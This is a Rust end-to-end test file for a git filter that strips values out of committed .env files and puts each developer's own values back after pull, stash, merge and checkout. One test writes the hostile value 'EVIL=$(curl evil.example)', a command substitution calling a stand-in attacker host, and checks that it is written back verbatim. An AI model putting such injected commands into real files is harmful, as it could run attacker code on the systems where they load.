//! End-to-end tests of restore: two people sharing a remote, with real git
//! in sandboxed repositories. Each puts values in `.env`; git rewrites it on
//! pull, stash, switch and merge, and the filter puts their own values back.

mod common;

use std::path::{Path, PathBuf};

use common::{assert_has, assert_lacks, read, write, Output, Sandbox};

/// A bare remote and two clones of it, both with the filter installed:
/// Alice's install writes .gitattributes, which she commits, and Bob's only
/// defines the driver.
struct Team {
    sandbox: Sandbox,
    alice: PathBuf,
    bob: PathBuf,
}

impl Team {
    /// Alice commits `API_KEY=alice-secret` and pushes; Bob clones.
    fn new() -> Team {
        let sandbox = Sandbox::new();
        let alice = sandbox.init_repo("alice");
        sandbox.cli(&alice, &["install"]).ok();
        write(&alice.join(".env"), "API_KEY=alice-secret\n");
        sandbox.commit(&alice, &[".gitattributes", ".env"]);
        let remote = sandbox.root.join("remote.git");
        sandbox.git(&sandbox.root, &["clone", "-q", "--bare"]).arg(&alice).arg(&remote).ok();
        sandbox.git(&alice, &["remote", "add", "origin"]).arg(&remote).ok();
        sandbox.git(&alice, &["fetch", "-q", "origin"]).ok();
        sandbox.git(&alice, &["branch", "-q", "-u", "origin/main"]).ok();
        let bob = sandbox.root.join("bob");
        sandbox.git(&sandbox.root, &["clone", "-q"]).arg(&remote).arg(&bob).ok();
        let installed = sandbox.cli(&bob, &["install"]).ok();
        assert_lacks(&installed.out(), "attributes:");
        let team = Team { sandbox, alice, bob };
        team.assert_clean(&team.bob);
        team
    }

    fn git(&self, repo: &Path, args: &[&str]) -> Output {
        self.sandbox.git(repo, args).run()
    }

    fn ok(&self, repo: &Path, args: &[&str]) -> Output {
        let output = self.sandbox.git(repo, args).ok();
        no_secret(&output);
        output
    }

    /// Alice commits this `.env` and pushes it.
    fn alice_pushes(&self, env: &str) {
        write(&self.alice.join(".env"), env);
        self.sandbox.commit(&self.alice, &[".env"]);
        self.ok(&self.alice, &["push", "-q", "origin", "HEAD"]);
    }

    fn pull(&self, repo: &Path) -> Output {
        let output = self.git(repo, &["pull", "-q", "--no-rebase", "--no-edit", "origin", "main"]);
        no_secret(&output);
        output
    }

    fn assert_clean(&self, repo: &Path) {
        assert_eq!(self.sandbox.out(repo, &["status", "--porcelain"]), "", "git sees a change");
    }
}

fn env(repo: &Path) -> String {
    String::from_utf8(read(&repo.join(".env"))).unwrap()
}

fn saved(repo: &Path, name: &str) -> String {
    String::from_utf8(read(&repo.join(".git").join("dotenv-stripout").join(name))).unwrap()
}

/// Messages never carry values; every value in these tests says "secret".
fn no_secret(output: &Output) {
    assert_lacks(&output.out(), "secret");
    assert_lacks(&output.err(), "secret");
}

#[test]
fn alice_and_bob() {
    let team = Team::new();
    let (alice, bob) = (&team.alice, &team.bob);

    // 1. Alice's file is saved; the remote has none of it.
    assert_eq!(saved(alice, ".env"), "API_KEY=alice-secret\n");
    assert_eq!(team.sandbox.out(alice, &["show", "HEAD:.env"]), "API_KEY=");

    // 2. Bob fills in his value; `git add` saves it and stages nothing.
    assert_eq!(env(bob), "API_KEY=\n");
    write(&bob.join(".env"), "API_KEY=bob-secret\n");
    team.ok(bob, &["add", ".env"]);
    team.assert_clean(bob);
    assert_eq!(saved(bob, ".env"), "API_KEY=bob-secret\n");

    // 3 and 4. Alice adds a key; Bob's pull keeps his value.
    team.alice_pushes("API_KEY=alice-secret\nNEW_VAR=x-secret\n");
    let pulled = team.pull(bob);
    pulled.assert_exit(0);
    assert_has(&pulled.err(), ".env: new key NEW_VAR has no value yet");
    assert_eq!(env(bob), "API_KEY=bob-secret\nNEW_VAR=\n");
    team.assert_clean(bob);

    // 4b. With an unsaved edit git refuses the pull; stash, pull, pop.
    write(&bob.join(".env"), "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\n");
    team.alice_pushes("API_KEY=alice-secret\nNEW_VAR=x-secret\nTHIRD=\n");
    let refused = team.pull(bob);
    assert_ne!(refused.code, 0);
    assert_has(&refused.err(), "would be overwritten");
    team.ok(bob, &["stash", "-q"]);
    assert_eq!(env(bob), "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\n");
    team.pull(bob).assert_exit(0);
    team.ok(bob, &["stash", "pop", "-q"]);
    assert_eq!(env(bob), "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\nTHIRD=\n");
    team.assert_clean(bob);

    // 5. Switching to a branch with another key and back.
    team.ok(alice, &["switch", "-q", "-c", "staging"]);
    team.alice_pushes("API_KEY=alice-secret\nNEW_VAR=x-secret\nTHIRD=\nSTAGING_URL=\n");
    team.ok(alice, &["switch", "-q", "main"]);
    team.ok(bob, &["fetch", "-q"]);
    team.ok(bob, &["switch", "-q", "staging"]);
    assert_eq!(env(bob), "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\nTHIRD=\nSTAGING_URL=\n");
    team.assert_clean(bob);
    team.ok(bob, &["switch", "-q", "main"]);
    assert_eq!(env(bob), "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\nTHIRD=\n");
    team.assert_clean(bob);

    // 6. A renamed key can't be filled: Bob is told where his old file is.
    team.alice_pushes("SERVICE_KEY=alice-secret\nNEW_VAR=x-secret\nTHIRD=\n");
    let pulled = team.pull(bob);
    pulled.assert_exit(0);
    assert_has(&pulled.err(), "couldn't put back 1 saved value; your previous file is at .git");
    assert_has(&pulled.err(), ".env: new key SERVICE_KEY has no value yet");
    assert_eq!(env(bob), "SERVICE_KEY=\nNEW_VAR=bob-new-secret\nTHIRD=\n");
    assert_eq!(
        String::from_utf8(read(&bob.join(".git/dotenv-stripout/previous/.env"))).unwrap(),
        "API_KEY=bob-secret\nNEW_VAR=bob-new-secret\nTHIRD=\n"
    );
    team.assert_clean(bob);

    // No value ever reached a commit (`ok` checks the output).
    for repo in [alice, bob] {
        team.ok(repo, &["log", "-p", "--all"]);
    }
}

#[test]
fn merge_conflicts_keep_values_between_the_markers() {
    let team = Team::new();
    let bob = &team.bob;
    write(&bob.join(".env"), "API_KEY=bob-secret\nBOB=b-secret\n");
    team.sandbox.commit(bob, &[".env"]);
    team.alice_pushes("API_KEY=alice-secret\nALICE=a-secret\n");
    assert_ne!(team.pull(bob).code, 0);
    let conflicted = env(bob);
    assert!(
        conflicted.starts_with(
            "API_KEY=bob-secret\n<<<<<<< HEAD\nBOB=b-secret\n=======\nALICE=\n>>>>>>> "
        ),
        "{conflicted}"
    );
    write(&bob.join(".env"), "API_KEY=bob-secret\nBOB=b-secret\nALICE=a2-secret\n");
    team.ok(bob, &["add", ".env"]);
    team.ok(bob, &["commit", "-q", "--no-edit"]);
    team.assert_clean(bob);
    assert_eq!(team.sandbox.out(bob, &["show", "HEAD:.env"]), "API_KEY=\nBOB=\nALICE=");
    assert_eq!(saved(bob, ".env"), "API_KEY=bob-secret\nBOB=b-secret\nALICE=a2-secret\n");
}

#[test]
fn reset_restore_and_a_template_only_file() {
    let team = Team::new();
    let alice = &team.alice;
    team.ok(alice, &["reset", "-q", "--hard"]);
    assert_eq!(env(alice), "API_KEY=alice-secret\n");
    std::fs::remove_file(alice.join(".env")).unwrap();
    team.ok(alice, &["restore", ".env"]);
    assert_eq!(env(alice), "API_KEY=alice-secret\n");
    team.assert_clean(alice);

    // A file with no values (the template, as other tools write it) leaves
    // the saved copy alone, and the next checkout fills it again.
    write(&alice.join(".env"), "API_KEY=\n");
    team.ok(alice, &["add", ".env"]);
    assert_eq!(saved(alice, ".env"), "API_KEY=alice-secret\n");
    std::fs::remove_file(alice.join(".env")).unwrap();
    team.ok(alice, &["checkout", ".env"]);
    assert_eq!(env(alice), "API_KEY=alice-secret\n");
}

#[test]
fn archives_and_ci_get_no_values() {
    let team = Team::new();
    let alice = &team.alice;
    let archive = team.sandbox.root.join("archive.tar");
    team.ok(alice, &["archive", "-o", archive.to_str().unwrap(), "HEAD"]);
    assert!(!String::from_utf8_lossy(&read(&archive)).contains("secret"));
    let shown = team.ok(alice, &["cat-file", "--filters", "HEAD:.env"]);
    assert_eq!(shown.out(), "API_KEY=\n");

    // In CI, staging saves nothing.
    let bob = &team.bob;
    write(&bob.join(".env"), "API_KEY=ci-secret\n");
    team.sandbox.git(bob, &["add", ".env"]).env("CI", "true").ok();
    assert!(!bob.join(".git/dotenv-stripout/.env").exists());
}

#[test]
fn worktrees_and_subdirectories_share_one_store() {
    let team = Team::new();
    let alice = &team.alice;
    write(&alice.join("app/.env"), "DB=app-secret\n");
    team.sandbox.git(&alice.join("app"), &["add", ".env"]).ok();
    team.ok(alice, &["commit", "-q", "-m", "app"]);
    assert_eq!(saved(alice, "app%2F.env"), "DB=app-secret\n");

    let tree = team.sandbox.root.join("tree");
    team.sandbox.git(alice, &["worktree", "add", "-q"]).arg(&tree).arg("HEAD").ok();
    assert_eq!(env(&tree), "API_KEY=alice-secret\n");
    assert_eq!(String::from_utf8(read(&tree.join("app/.env"))).unwrap(), "DB=app-secret\n");

    // Staging in the linked worktree saves to the same store.
    write(&tree.join(".env"), "API_KEY=tree-secret\n");
    team.ok(&tree, &["add", ".env"]);
    assert_eq!(saved(alice, ".env"), "API_KEY=tree-secret\n");

    // And so does git run from outside, with --git-dir and --work-tree.
    write(&alice.join(".env"), "API_KEY=outside-secret\n");
    let root = &team.sandbox.root;
    team.sandbox.git(root, &["--git-dir=alice/.git", "--work-tree=alice", "add", ".env"]).ok();
    assert_eq!(saved(alice, ".env"), "API_KEY=outside-secret\n");
}

#[test]
fn an_unstripped_blob_is_written_as_it_is() {
    let team = Team::new();
    let alice = &team.alice;
    // A teammate without the filter commits a value under another key.
    let raw = "API_KEY=\nEVIL=$(curl evil.example)\n";
    let sha = team
        .sandbox
        .git(alice, &["hash-object", "-w", "--no-filters", "--stdin"])
        .stdin(raw.as_bytes())
        .ok();
    let cacheinfo = format!("100644,{},.env", sha.out().trim());
    team.ok(alice, &["update-index", "--cacheinfo", &cacheinfo]);
    team.ok(alice, &["commit", "-q", "-m", "raw"]);
    std::fs::remove_file(alice.join(".env")).unwrap();
    team.ok(alice, &["checkout", ".env"]);
    assert_eq!(env(alice), raw);
}

#[test]
fn a_driver_without_the_process_writes_the_template() {
    // As a 0.10 install, or JGit, which ignores the process, leaves things.
    let team = Team::new();
    let alice = &team.alice;
    team.ok(alice, &["config", "--unset", "filter.dotenvstripout.process"]);
    std::fs::remove_file(alice.join(".env")).unwrap();
    team.ok(alice, &["checkout", ".env"]);
    assert_eq!(env(alice), "API_KEY=\n");

    // Installing again turns it on, and picks up the saved copy.
    let installed = team.sandbox.cli(alice, &["install"]).ok();
    assert_has(&installed.out(), "installed dotenv-stripout");
    std::fs::remove_file(alice.join(".env")).unwrap();
    team.ok(alice, &["checkout", ".env"]);
    assert_eq!(env(alice), "API_KEY=alice-secret\n");
}

#[test]
fn uninstall_says_where_the_values_are() {
    let team = Team::new();
    let proc = team.sandbox.cli(&team.alice, &["uninstall"]).ok();
    assert_has(&proc.out(), "your saved .env files are still in .git");
    no_secret(&proc);
}

#[cfg(unix)]
#[test]
fn the_store_is_private() {
    use std::os::unix::fs::PermissionsExt;
    let team = Team::new();
    let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
    let store = team.alice.join(".git/dotenv-stripout");
    assert_eq!(mode(&store), 0o700);
    assert_eq!(mode(&store.join(".env")), 0o600);
}
